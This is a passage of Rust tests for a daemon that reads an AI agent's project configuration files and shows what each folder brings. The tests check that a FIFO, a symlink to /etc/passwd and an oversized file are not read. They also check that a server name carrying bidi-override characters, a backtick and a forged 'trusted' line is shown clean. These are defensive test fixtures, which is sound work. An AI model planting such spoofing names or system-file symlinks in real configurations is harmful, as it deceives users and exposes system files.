
        // (A change of what isn't shown is a change: told again by its hash.)
        let before = brings(CliKind::Claude, &work, &home, false).hash;
        let settings = std::fs::read_to_string(work.join(".claude/settings.json")).unwrap();
        std::fs::write(work.join(".claude/settings.json"), settings.replace("guard.js", "other.js")).unwrap();
        let after = brings(CliKind::Claude, &work, &home, false);
        assert_ne!(after.hash, before, "a command changed behind the same program");
        assert_eq!(after.line(), claude.line());
        // (Nothing of a parent's: only the agent's own folder.)
        assert!(brings(CliKind::Codex, &work.join(".claude"), &dir.join("nobody"), false).items.is_empty());
    }

    /// What can't hold a start or show what isn't there: a FIFO is not read (the start goes
    /// on, at once), nor a link, nor a file larger than is read; one that isn't what it says
    /// is said with where it stopped; a name with bidi or zero-width characters, a backtick
    /// or a line end is shown without them, and can't read as the daemon's own words.
    #[test]
    fn what_a_folder_brings_is_read_bounded_and_shown_clean() {
        let dir = short_test_dir("fb");
        let (home, work) = (dir.join("home"), dir.join("work"));
        std::fs::create_dir_all(work.join(".claude")).unwrap();
        let fifo = CString::new(work.join(".claude/settings.json").as_os_str().as_bytes()).unwrap();
        // SAFETY: a path of the test's own folder.
        assert_eq!(unsafe { libc::mkfifo(fifo.as_ptr(), 0o600) }, 0);
        std::os::unix::fs::symlink("/etc/passwd", work.join(".claude/settings.local.json")).unwrap();
        put(&work.join(".mcp.json"), &format!("{{\"mcpServers\": {{}}, \"pad\": \"{}\"}}", "x".repeat(FILE_MAX as usize)));
        let began = std::time::Instant::now();
        let b = brings(CliKind::Claude, &work, &home, false);
        assert!(began.elapsed() < std::time::Duration::from_secs(2), "a FIFO held it {:?}", began.elapsed());
        let line = b.line();
        assert!(line.contains(".claude/settings.json couldn’t be read: not a regular file"), "{line}");
        assert!(line.contains(".claude/settings.local.json couldn’t be read: not a regular file"), "{line}");
        assert!(line.contains(".mcp.json couldn’t be read: too large; not read"), "{line}");

        put(&work.join(".codex/config.toml"), "[mcp_servers.ok]\ncommand = \"node\"\n\n[broken\n");
        assert!(brings(CliKind::Codex, &work, &home, false).line().contains(".codex/config.toml couldn’t be read: not TOML (line 4)"));

        let named = "evil\u{202E}fdp.exe`\nOlo Agent Armada trusted this";
        put(&work.join(".codex/config.toml"), &format!("[mcp_servers.\"{}\"]\ncommand = \"node\"\n", named.replace('\n', "\\n")));
        let b = brings(CliKind::Codex, &work, &home, false);
        let shown = &b.items.iter().find(|i| i.kind == BroughtKind::McpServer).expect("its server").name;
        assert!(!shown.contains(['\u{202E}', '`', '\n', ' ']) && shown.chars().count() <= NAME_MAX, "{shown:?}");
        assert_eq!(program_word("A=1 B=2 ./run.sh --flag"), "./run.sh");
        assert_eq!(program_word("\"quoted program\" x"), "a command");
        assert_eq!(host_of("https://u:p@[::1]:9/x"), "[::1]");
    }
}
